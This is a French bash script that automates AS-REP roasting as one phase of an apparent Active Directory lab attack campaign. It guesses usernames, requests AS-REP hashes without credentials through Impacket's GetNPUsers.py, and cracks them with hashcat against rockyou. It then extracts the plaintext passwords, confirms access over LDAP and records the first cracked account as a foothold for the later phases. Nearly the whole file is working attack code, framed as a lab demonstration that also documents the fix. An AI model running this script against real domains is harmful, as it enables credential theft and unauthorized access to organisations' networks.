#!/usr/bin/env bash
#
# Phase 3.2 - AS-REP Roasting.
#
# C'est la seule attaque de la campagne qui ne demande AUCUN identifiant.
# Un compte portant UF_DONT_REQUIRE_PREAUTH recoit du controleur une reponse
# AS-REP chiffree avec sa cle sans avoir a prouver qu'il connait son mot de
# passe. Le type de chiffrement negocie etant RC4, cette cle EST le condensat
# NT : elle part en cassage hors ligne, sur le materiel de l'attaquant, sans
# aucun contact ulterieur avec le domaine.
#
# C'est donc par la que la campagne commence, et c'est elle qui fournit le
# premier compte dont tout le reste decoule.
#
# Usage :
#   ./02-asrep-roasting.sh
#   ETAT_LAB=30-corrige ./02-asrep-roasting.sh
#   MODE_DEMO=1 ./02-asrep-roasting.sh
#
cd "$(dirname "$0")" || exit 1
source ./00-commun.sh

banniere "Phase 3.2 : AS-REP Roasting (etat $ETAT_LAB)"

preuves_init '05-asrep' || exit 1
verifier_horloge || exit 1
verifier_outils GetNPUsers.py hashcat || {
    log 'Outils indispensables absents, abandon.' ERR
    exit 1
}

# --------------------------------------------------------------------------
# Liste de noms
#
# Produite par la phase de reconnaissance. A defaut, on retombe sur une liste
# construite a partir des conventions de nommage usuelles : c'est exactement
# ce que ferait un attaquant qui n'a rien d'autre.
# --------------------------------------------------------------------------
LISTE_RECON="$RACINE_PREUVES/02-reconnaissance/utilisateurs.txt"
LISTE="$DOSSIER_PREUVES/noms-candidats.txt"

if [ -s "$LISTE_RECON" ]; then
    cp "$LISTE_RECON" "$LISTE"
    log "Liste reprise de la reconnaissance : $(wc -l < "$LISTE") noms" OK
else
    log 'Pas de liste issue de la reconnaissance, repli sur les conventions.' WARN
    cat > "$LISTE" <<'NOMS'
administrator
j.martin
l.fontaine
y.breton
o.chevalier
c.bernard
t.dubois
a.rousseau
h.perrin
f.girard
z.olivier
i.lemaire
NOMS
fi

# --------------------------------------------------------------------------
# 1. Demande des reponses AS-REP
# --------------------------------------------------------------------------
log ''
log '--- 1. Demande des reponses AS-REP, sans aucun identifiant ---'

HASHES="$DOSSIER_PREUVES/asrep.hash"

# -no-pass : on n'envoie AUCUN mot de passe. C'est tout l'interet.
# -format hashcat : produit directement la forme $krb5asrep$23$ attendue.
ECRAN_LIGNES=6
ECRAN_CLE=1   # etape cle de la video : les hachages obtenus sans aucun identifiant
trace '01-getnpusers' \
    GetNPUsers.py "$DOMAINE_FQDN/" \
        -usersfile "$LISTE" \
        -dc-ip "$DC_IP" \
        -no-pass \
        -format hashcat \
        -outputfile "$HASHES"

# « grep -c » imprime 0 ET sort en code 1 quand rien ne correspond : un
# « || echo 0 » rendrait la chaine "0\n0", que « -eq » refuse. On prend la
# sortie telle quelle et on comble le vide avec l'expansion ${x:-0}.
NB_HASH=0
if [ -s "$HASHES" ]; then
    NB_HASH=$(grep -c '^\$krb5asrep\$' "$HASHES" 2>/dev/null)
    NB_HASH=${NB_HASH:-0}
fi

log ''
log "Reponses chiffrees obtenues : $NB_HASH" VULN

if [ "$NB_HASH" -eq 0 ]; then
    # On OBSERVE ce qu'Impacket a reellement ecrit, on ne l'affirme pas.
    # Le KDC renvoie bien KDC_ERR_PREAUTH_REQUIRED sur le fil, mais ce code
    # N'APPARAIT PAS dans la sortie : GetNPUsers.py le reconnait et le reecrit
    # en "User <nom> doesn't have UF_DONT_REQUIRE_PREAUTH set". Les codes qu'il
    # ne traite pas specialement, eux, passent bruts -- d'ou les
    # "Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(...)" du meme fichier. Ce
    # contraste, dans une seule et meme trace, est la preuve de la traduction.
    # Citer le code theorique a la place de la ligne produite reste une faute
    # de preuve devant un jury : ce qui se cite est ce que la trace contient.
    SORTIE_AS="$DOSSIER_PREUVES/01-getnpusers.txt"
    NB_PREAUTH=$(grep -c "doesn't have UF_DONT_REQUIRE_PREAUTH set" "$SORTIE_AS" 2>/dev/null)
    NB_PREAUTH=${NB_PREAUTH:-0}
    NB_REVOQUE=$(grep -c 'KDC_ERR_CLIENT_REVOKED' "$SORTIE_AS" 2>/dev/null)
    NB_REVOQUE=${NB_REVOQUE:-0}

    log ''
    log 'AUCUNE reponse AS-REP chiffree.' OK
    if [ "$NB_PREAUTH" -gt 0 ]; then
        log "$NB_PREAUTH compte(s) ecarte(s) : \"doesn't have UF_DONT_REQUIRE_PREAUTH set\"." OK
        log "Le drapeau 0x400000 est retire : le KDC exige a nouveau la" OK
        log "pre-authentification, et Impacket reecrit son refus sous ce libelle." OK
    fi
    if [ "$NB_REVOQUE" -gt 0 ]; then
        log "$NB_REVOQUE compte(s) verrouille(s) : KDC_ERR_CLIENT_REVOKED." WARN
    fi
    if [ "$NB_PREAUTH" -eq 0 ] && [ "$NB_REVOQUE" -eq 0 ]; then
        log 'Cause non identifiee dans la sortie brute. A lire a la main :' WARN
        log "  $SORTIE_AS" WARN
    fi
    log ''
    if [ "$ETAT_LAB" = '20-vulnerable' ]; then
        log "Sur 20-vulnerable c'est anormal : verifie que le scenario 2.2" WARN
        log 'a bien ete applique sur DC01.' WARN
        exit 1
    fi
    log "Sur $ETAT_LAB, C'EST LE RESULTAT ATTENDU." OK
    log "Ce n'est pas un cassage qui echoue : c'est une attaque qui n'a plus" OK
    log 'de matiere premiere. Le correctif tient en un bit de' OK
    log 'userAccountControl, et il supprime la technique, pas sa difficulte.' OK
    ce_que_ca_prouve "La pre-authentification Kerberos est retablie : rien a casser."
    exit 2
fi

ce_que_ca_prouve "$NB_HASH condensats obtenus SANS le moindre identifiant."
pause_demo

# --------------------------------------------------------------------------
# 2. Cassage hors ligne
# --------------------------------------------------------------------------
log ''
log '--- 2. Cassage hors ligne, aucun contact avec le domaine ---'

# Le dictionnaire n'est pas livre avec Ubuntu : on le cherche aux endroits
# habituels avant d'abandonner.
DICO=''
for candidat in \
    "${DICO_ROCKYOU:-}" \
    "$HOME/rockyou.txt" \
    /usr/share/wordlists/rockyou.txt \
    /opt/wordlists/rockyou.txt
do
    [ -n "$candidat" ] && [ -s "$candidat" ] && { DICO="$candidat"; break; }
done

if [ -z "$DICO" ]; then
    log 'rockyou.txt introuvable. Indique son chemin :' ERR
    log '  DICO_ROCKYOU=/chemin/rockyou.txt ./02-asrep-roasting.sh' ERR
    exit 1
fi
log "Dictionnaire : $DICO ($(wc -l < "$DICO") entrees)"

POTFILE="$DOSSIER_PREUVES/hashcat.potfile"

# -m 18200 : Kerberos 5 AS-REP etype 23 (RC4).
# --force  : KALI01 est une instance EC2 sans GPU ; hashcat refuse sinon de
#            tourner sur le processeur avec un avertissement bloquant.
# --potfile-path : le potfile par defaut est partage entre toutes les
#            executions, ce qui fait afficher "0 new" sur un rejeu et donne
#            l'illusion d'un echec. Un potfile par campagne evite ce faux
#            negatif dans les preuves.
# hashcat redessine son bloc d'etat en continu : une vingtaine de lignes
# reecrites sans arret, inexploitables une fois comprimees au montage.
# A l'ecran on garde l'etat et le nombre de hachages recuperes.
ECRAN_FILTRE=filtre_hashcat
trace '02-hashcat-dictionnaire' \
    hashcat -m 18200 -a 0 "$HASHES" "$DICO" \
        --force --potfile-path "$POTFILE"

ECRAN_FILTRE=filtre_motdepasse
ECRAN_LIGNES=6
ECRAN_CLE=1   # etape cle de la video : les mots de passe casses
trace '03-hashcat-resultats' \
    hashcat -m 18200 "$HASHES" --show --potfile-path "$POTFILE"

# --------------------------------------------------------------------------
# 3. Extraction du butin
# --------------------------------------------------------------------------
log ''
log '--- 3. Comptes compromis ---'

# Forme rendue par --show :  $krb5asrep$23$user@REALM:...:motdepasse
RESULTATS="$DOSSIER_PREUVES/03-hashcat-resultats.txt"
CASSES="$DOSSIER_PREUVES/comptes-casses.txt"
: > "$CASSES"

if [ -s "$RESULTATS" ]; then
    grep '^\$krb5asrep\$' "$RESULTATS" 2>/dev/null | while IFS= read -r ligne; do
        compte=$(printf '%s' "$ligne" | sed -n 's/^\$krb5asrep\$23\$\([^@]*\)@.*/\1/p')
        motdepasse="${ligne##*:}"
        [ -n "$compte" ] && [ -n "$motdepasse" ] && \
            printf '%s:%s\n' "$compte" "$motdepasse" >> "$CASSES"
    done
fi

NB_CASSES=0
[ -s "$CASSES" ] && NB_CASSES=$(wc -l < "$CASSES")

log "Comptes casses : $NB_CASSES sur $NB_HASH"
if [ "$NB_CASSES" -gt 0 ]; then
    while IFS=: read -r compte motdepasse; do
        log "  $compte : $motdepasse" VULN
    done < "$CASSES"
fi

if [ "$NB_CASSES" -eq 0 ]; then
    log ''
    log 'Des condensats ont ete obtenus mais aucun ne tombe au dictionnaire.' OK
    log 'Les mots de passe resistent : la campagne ne peut pas continuer par' OK
    log 'cette voie.' OK
    exit 2
fi

# --------------------------------------------------------------------------
# 4. Verification : le mot de passe ouvre bien une session
# --------------------------------------------------------------------------
log ''
log "--- 4. Verification de l'acces ---"

# On retient le premier compte casse comme point d'appui de toute la suite.
PIVOT_USER=$(head -1 "$CASSES" | cut -d: -f1)
PIVOT_PASS=$(head -1 "$CASSES" | cut -d: -f2-)

if command -v nxc >/dev/null 2>&1; then
    trace '04-verification-acces' \
        nxc ldap "$DC_IP" -u "$PIVOT_USER" -p "$PIVOT_PASS" -d "$DOMAINE_FQDN"
else
    trace '04-verification-acces' \
        ldapsearch -x -LLL -H ldap://"$DC_IP" \
            -D "$PIVOT_USER@$DOMAINE_FQDN" -w "$PIVOT_PASS" \
            -s base -b "DC=pfa,DC=local" dn
fi

butin_ecrire 'PIVOT_USER' "$PIVOT_USER"
butin_ecrire 'PIVOT_PASS' "$PIVOT_PASS"

# --------------------------------------------------------------------------
log ''
log '--- Bilan ---'
log "Compte de pied dans la porte : $PIVOT_USER" VULN
log 'Obtenu sans aucun identifiant prealable, sur un compte sans privilege.'
log 'Toute la suite de la campagne en decoule.'
ce_que_ca_prouve "Un compte du domaine est compromis, sans credential de depart."
log ''
log "Preuves : $DOSSIER_PREUVES"
log "Butin   : $BUTIN"
